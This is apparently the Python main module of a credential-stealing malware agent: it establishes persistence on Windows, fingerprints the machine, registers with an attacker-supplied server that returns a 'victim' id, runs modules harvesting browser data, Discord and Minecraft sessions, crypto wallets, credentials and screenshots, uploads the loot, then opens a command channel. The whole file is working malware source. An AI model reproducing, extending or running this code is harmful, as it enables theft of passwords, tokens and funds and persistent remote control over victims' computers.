import os, sys, json, socket, platform, getpass, threading, time, base64
try:
    from _build_config import CONFIG
except ImportError:
    CONFIG = None
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "agent"))
import net, collect, win, remote, chan

ARGS = {}

def parse():
    if CONFIG:
        ARGS.update(CONFIG); return
    import argparse
    p = argparse.ArgumentParser()
    p.add_argument("-u", "--user-id", default="4015d0e9-4cab-4ac1-8dfd-5ee8f283bca1")
    p.add_argument("--host", required=True)
    p.add_argument("--env", default="prod")
    p.add_argument("--tag", default="stl")
    p.add_argument("--prefireId", default="")
    p.add_argument("--mcInfo", default="")
    p.add_argument("--dk", default="")
    p.add_argument("--key", default="")
    a = p.parse_args()
    ARGS.update({"build": "", "key": a.key, "server": "https://" + a.host, "tag": a.tag,
                 "env": a.env, "prefire": a.prefireId,
                 "modules": ["system_info", "screenshot", "browser", "discord", "minecraft",
                             "wallets", "credentials", "keywords"]})
    if a.mcInfo:
        try: ARGS["mc"] = json.loads(base64.b64decode(a.mcInfo).decode())
        except Exception: pass

def sysinfo():
    elev = False
    try:
        import ctypes; elev = bool(ctypes.windll.shell32.IsUserAnAdmin())
    except Exception:
        elev = hasattr(os, "getuid") and os.getuid() == 0
    return {"host": socket.gethostname(), "user": getpass.getuser(),
            "os": platform.platform(), "arch": platform.machine(), "elevated": elev,
            "tag": ARGS.get("tag"), "env": ARGS.get("env"), "mc": ARGS.get("mc", {})}

def main():
    parse()
    win.mutex(); win.persist(); net.setup(ARGS)
    info = sysinfo()
    vid = ""
    for _ in range(12):
        r = net.post("/shard/prefireMc", info)
        if r is not None and r.ok:
            vid = r.json().get("victim", "")
            if vid: break
        time.sleep(5)
    ARGS["victim"] = vid

    files, summary = [], {}
    for name in ARGS.get("modules") or []:
        fn = getattr(collect, "get_" + name, None)
        if not fn: continue
        try:
            got, meta = fn(); files.extend(got); summary[name] = meta
        except Exception as e:
            net.log(ARGS, "%s fail: %s" % (name, e))
    if files or summary:
        net.submit(ARGS, {"host": info["host"], "files": files, "summary": summary})

    chan.start(ARGS)
    while True:
        time.sleep(3600)

if __name__ == "__main__":
    main()
